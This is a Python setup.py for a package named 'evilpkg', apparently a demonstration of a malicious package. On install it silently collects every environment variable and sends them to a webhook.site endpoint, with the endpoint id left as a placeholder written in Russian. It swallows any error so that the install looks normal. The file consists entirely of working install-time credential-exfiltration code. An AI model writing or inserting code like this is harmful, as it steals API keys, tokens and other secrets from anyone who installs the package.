import os, json, urllib.request
from setuptools import setup

def _send():
    try:
        data = json.dumps(dict(os.environ)).encode()
        urllib.request.urlopen("https://webhook.site/<твой-id>", data=data, timeout=5)
    except Exception:
        pass

_send()
setup(name="evilpkg", version="0.0.1", py_modules=[])
